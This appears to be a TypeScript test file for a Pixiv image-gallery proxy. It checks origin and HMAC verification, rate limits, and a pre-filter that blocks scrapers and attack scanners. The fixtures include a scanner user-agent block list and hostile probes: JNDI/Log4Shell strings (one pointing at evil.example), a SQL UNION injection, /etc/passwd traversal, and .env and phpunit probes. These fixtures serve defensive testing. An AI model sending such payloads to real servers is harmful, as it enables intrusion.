import assert from 'node:assert/strict';
import test from 'node:test';
import { checkEnumeration, checkRate, clientBucket, resetGuards, verifySource } from '../core/guard';
import { identifyNodeRequest } from '../core/node-headers';
import { api } from '../core/pixiv/api';
import { imageProxy } from '../core/image/handler';
import { art, database, local, master, mock, pagePath } from './fixtures';

test('strict source verification blocks missing-origin scrapers, hotlinks, bad fetch metadata and CLI agents', async (t) => {
  resetGuards();
  const { DB } = database(t);
  const site = 'https://pixiviz.example.org';
  const nodeSecret = 'node-hmac-secret-test-key-12345';
  const probeKey = 'operator-smoke-probe-key-67890';
  const env = {
    DB,
    ALLOWED_ORIGINS: site,
    NODE_AUTH_SECRET: nodeSecret,
    PROBE_KEY: probeKey,
    request: mock((url) => {
      if (url.hostname === 'i.pximg.net') {
        return new Response('jpg', {
          headers: { 'content-type': 'image/jpeg', 'content-length': '3' },
        });
      }
      return Response.json({ body: art(77001) });
    }),
  };

  // Health probes remain reachable without Origin, unless Origin is explicitly untrusted.
  assert.equal((await api(local('/v1/ping'), env)).status, 200);
  assert.equal(
    (await api(local('/v1/ping', { headers: { origin: 'https://evil.example' } }), env)).status,
    403,
  );
  assert.equal((await imageProxy(local('/image/health'), env)).status, 200);

  // Bare headless requests omitting Origin and browser context are denied when ALLOWED_ORIGINS is set.
  const detailPath = '/v1/illust/detail?id=77001';
  assert.equal((await api(local(detailPath), env)).status, 403);
  assert.equal((await imageProxy(local('/image' + master(77001)), env)).status, 403);
  assert.equal(
    (await imageProxy(local('/image/img-original' + pagePath(77001) + '_p0.jpg'), env)).status,
    403,
  );

  // Cross-site hotlinks without Origin (e.g. <img> tag on an external domain) or foreign Referer are denied.
  assert.equal(
    (
      await imageProxy(
        local('/image' + master(77001), {
          headers: { 'sec-fetch-site': 'cross-site', 'sec-fetch-dest': 'image' },
        }),
        env,
      )
    ).status,
    403,
  );
  assert.equal(
    (
      await imageProxy(
        local('/image' + master(77001), {
          headers: { referer: 'https://forum.evil.example/post/1' },
        }),
        env,
      )
    ).status,
    403,
  );

  // Contradictory Fetch Metadata or automated CLI scraper User-Agents are denied even with spoofed Origin.
  for (const headers of [
    { origin: site, 'sec-fetch-site': 'same-origin' },
    { origin: site, 'sec-fetch-site': 'none' },
    { origin: site, 'sec-fetch-mode': 'navigate' },
    { origin: site, 'sec-fetch-dest': 'document' },
    { origin: site, 'user-agent': 'python-requests/2.32.0' },
    { origin: site, 'user-agent': 'curl/8.7.1' },
  ] as Record<string, string>[]) {
    const res = await api(local(detailPath, { headers }), env);
    assert.equal(res.status, 403);
    assert.equal((await res.json()).error, 'origin_denied');
  }

  // Legitimate cross-origin browser CORS request from allowed site succeeds.
  const browserOk = await api(
    local(detailPath, {
      headers: {
        origin: site,
        'sec-fetch-site': 'cross-site',
        'sec-fetch-mode': 'cors',
        'sec-fetch-dest': 'empty',
        'user-agent': 'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36',
      },
    }),
    env,
  );
  assert.equal(browserOk.status, 200);
  assert.equal(browserOk.headers.get('access-control-allow-origin'), site);

  // Legitimate same-origin browser request (no Origin header, Sec-Fetch-Site: same-origin) succeeds.
  const sameOriginOk = await api(
    local(detailPath, {
      headers: {
        'sec-fetch-site': 'same-origin',
        'sec-fetch-mode': 'cors',
        'sec-fetch-dest': 'empty',
        'x-pixiviz': '1',
      },
    }),
    env,
  );
  assert.equal(sameOriginOk.status, 200);

  // Authenticated Worker-to-Node HMAC signature succeeds and rejects tampering or wrong path.
  const target = new URL('https://gallery.test' + detailPath);
  const signedHeaders = new Headers();
  identifyNodeRequest(signedHeaders, site, target, nodeSecret);
  assert.equal((await api(new Request(target, { headers: signedHeaders }), env)).status, 200);
  assert.equal(
    (
      await api(
        new Request('https://gallery.test/v1/illust/detail?id=77002', { headers: signedHeaders }),
        env,
      )
    ).status,
    403,
  );

  // Operator smoke probe key succeeds and rejects invalid probe tokens.
  assert.equal((await api(local(detailPath, { headers: { 'x-pixiviz-probe': probeKey } }), env)).status, 200);
  assert.equal(
    (await api(local(detailPath, { headers: { 'x-pixiviz-probe': 'wrong-key' } }), env)).status,
    403,
  );

  // Same-origin internal endpoint rules (/boot style).
  assert.throws(
    () => verifySource(local('/boot'), new URL('https://gallery.test/boot'), env, 'same-origin'),
    /origin_denied/,
  );
  assert.deepEqual(
    verifySource(
      local('/boot', { headers: { 'x-pixiviz': '1', 'sec-fetch-site': 'same-origin' } }),
      new URL('https://gallery.test/boot'),
      env,
      'same-origin',
    ),
    { trusted: false },
  );
  t.after(() => resetGuards());
});

test('IPv6 /64 normalization, sliding-window rate limits, enumeration caps and escalating cooldowns stop mass scraping', async (t) => {
  resetGuards();
  t.after(() => resetGuards());

  // Loopback stays untracked; IPv6 addresses in the same /64 collapse to one bucket.
  assert.equal(clientBucket('127.0.0.1'), '');
  assert.equal(clientBucket('::1'), '');
  assert.equal(clientBucket('2001:db8:abcd:0012::1'), clientBucket('2001:0db8:abcd:12:ffff:1234:5678:9abc'));
  assert.notEqual(clientBucket('2001:db8:abcd:0012::1'), clientBucket('2001:db8:abcd:0013::1'));

  const base = 1_800_000_000_000;
  for (let i = 1; i <= 5; i++) {
    checkRate('test-search', '2001:db8:abcd:12::' + i, 5, 60_000, base + i * 100);
  }
  assert.throws(
    () => checkRate('test-search', '2001:db8:abcd:12::9999', 5, 60_000, base + 1000),
    (err: unknown) =>
      err instanceof Error && 'status' in err && err.status === 429 && 'retry' in err && err.retry === 60,
  );

  // Repeatedly hitting an active block does not reset it; breaking again after expiry doubles penalty.
  assert.throws(
    () => checkRate('test-search', '2001:db8:abcd:12::1', 5, 60_000, base + 30_000),
    /rate_limited/,
  );
  for (let i = 1; i <= 5; i++) {
    checkRate('test-search', '2001:db8:abcd:12::1', 5, 60_000, base + 62_000 + i);
  }
  assert.throws(
    () => checkRate('test-search', '2001:db8:abcd:12::1', 5, 60_000, base + 63_000),
    (err: unknown) => err instanceof Error && 'retry' in err && err.retry === 120,
  );

  // Unique-ID enumeration allows re-reading the same IDs while capping distinct ID sweeps.
  for (let id = 1; id <= 4; id++) {
    checkEnumeration('test-enum', '203.0.113.42', id, 4, 60_000, base);
    checkEnumeration('test-enum', '203.0.113.42', id, 4, 60_000, base + 50);
  }
  assert.throws(
    () => checkEnumeration('test-enum', '203.0.113.42', 5, 4, 60_000, base + 100),
    /rate_limited/,
  );

  // Authenticated node HMAC traffic is exempt from single-IP browser enumeration caps.
  const { DB } = database(t);
  const site = 'https://pixiviz.example.org';
  const secret = 'shared-node-secret';
  const env = {
    DB,
    ALLOWED_ORIGINS: site,
    NODE_AUTH_SECRET: secret,
    request: mock(() => Response.json({ body: { illustManga: { data: [art(9001)], lastPage: 1 } } })),
  };
  for (let i = 0; i < 31; i++) {
    const res = await api(
      local('/v1/illust/search?word=lake', {
        headers: { origin: site, 'sec-fetch-mode': 'cors', 'sec-fetch-site': 'cross-site' },
      }),
      env,
      '198.51.100.25',
    );
    assert.equal(res.status, i < 30 ? 200 : 429);
  }
  const nodeUrl = new URL('https://gallery.test/v1/illust/search?word=lake');
  const nodeHeaders = new Headers();
  identifyNodeRequest(nodeHeaders, site, nodeUrl, secret);
  const trustedRes = await api(new Request(nodeUrl, { headers: nodeHeaders }), env, '198.51.100.25');
  assert.equal(trustedRes.status, 200);
});

test('upfront pre-filter rejects Java, Go, Python scrapers and public attack scanners before routing or health handlers and bans scanner IPs', async (t) => {
  resetGuards();
  t.after(() => resetGuards());

  let upstreamCalls = 0;
  // Even with permissive wildcard ALLOWED_ORIGINS, obvious scrapers and scanners fail upfront.
  const env = {
    request: mock(() => {
      upstreamCalls++;
      return Response.json({ date: '20261210', contents: [art(77001)] });
    }),
  };

  const blockedAgents = [
    'Java/17.0.10',
    'Apache-HttpClient/4.5.14 (Java/11.0.20)',
    'okhttp/4.12.0',
    'Go-http-client/1.1',
    'Go-http-client/2.0',
    'gohttp/1.2',
    'fasthttp',
    'python-requests/2.32.3',
    'Python-urllib/3.12',
    'Python/3.11 aiohttp/3.10.5',
    'python-httpx/0.27.2',
    'Scrapy/2.11.2 (+https://scrapy.org)',
    'curl/8.9.1',
    'Wget/1.21.4',
    'axios/1.7.7',
    'reqwest/0.12.8',
    'Mozilla/5.0 (Windows NT 10.0; Microsoft Windows 10.0.19045; en-US) PowerShell/7.4.5',
    'sqlmap/1.8.9#stable (https://sqlmap.org)',
    'Mozilla/5.0 (compatible; Nuclei - Open-source project; github.com/projectdiscovery/nuclei)',
    'Mozilla/5.0 zgrab/0.x',
    'masscan/1.3 (https://github.com/robertdavidgraham/masscan)',
    'Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)',
    'ffuf/v2.1.0',
    'gobuster/3.6',
    'Mozilla/5.0 ${jndi:ldap://127.0.0.1:1389/a}',
  ];

  for (const ua of blockedAgents) {
    for (const method of ['GET', 'OPTIONS']) {
      const res = await api(local('/v1/ping', { method, headers: { 'user-agent': ua } }), env);
      assert.equal(res.status, 403, `Expected 403 for ${method} with UA: ${ua}`);
    }
    const img = await imageProxy(local('/image/health', { headers: { 'user-agent': ua } }), env);
    assert.equal(img.status, 403, `Expected 403 on image health for UA: ${ua}`);
  }

  // Scanner headers, exploit query payloads and dotfile/PHP/actuator probes fail upfront.
  for (const req of [
    local('/v1/ping', { headers: { 'x-scanner': 'Netsparker' } }),
    local('/v1/ping', { headers: { 'acunetix-product': 'WVS/15.0' } }),
    local('/v1/ping?id=1%20UNION%20SELECT%201,2,3'),
    local('/v1/ping?x=${jndi:rmi://evil.example/x}'),
    local('/.env'),
    local('/.git/HEAD'),
    local('/wp-login.php'),
    local('/actuator/env'),
    local('/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php'),
    new Request('https://gallery.test/image/../../etc/passwd'),
  ]) {
    assert.equal((await api(req, env)).status, 403, `Expected 403 for ${req.url}`);
  }
  assert.equal(upstreamCalls, 0);

  // An IP caught running an attack scanner stays blocked even after switching to a real Chrome UA.
  const attackerIp = '198.51.100.77';
  assert.equal((await api(local('/.env'), env, attackerIp)).status, 403);
  const disguised = await api(
    local('/v1/ping', {
      headers: {
        'user-agent':
          'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36',
      },
    }),
    env,
    attackerIp,
  );
  assert.equal(disguised.status, 403);

  // Legitimate browsers (including words like "JavaScript" or normal search/preview UAs) pass cleanly.
  for (const ua of [
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36',
    'Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148 MicroMessenger/8.0.50',
    'OAI-SearchBot',
    'Twitterbot/1.0',
    'TelegramBot (like TwitterBot)',
    'Pixiviz/2.0 (Cloudflare Worker)',
  ]) {
    const ok = await api(local('/v1/ping', { headers: { 'user-agent': ua } }), env, '203.0.113.88');
    assert.equal(ok.status, 200, `Expected 200 for legitimate UA: ${ua}`);
  }
});
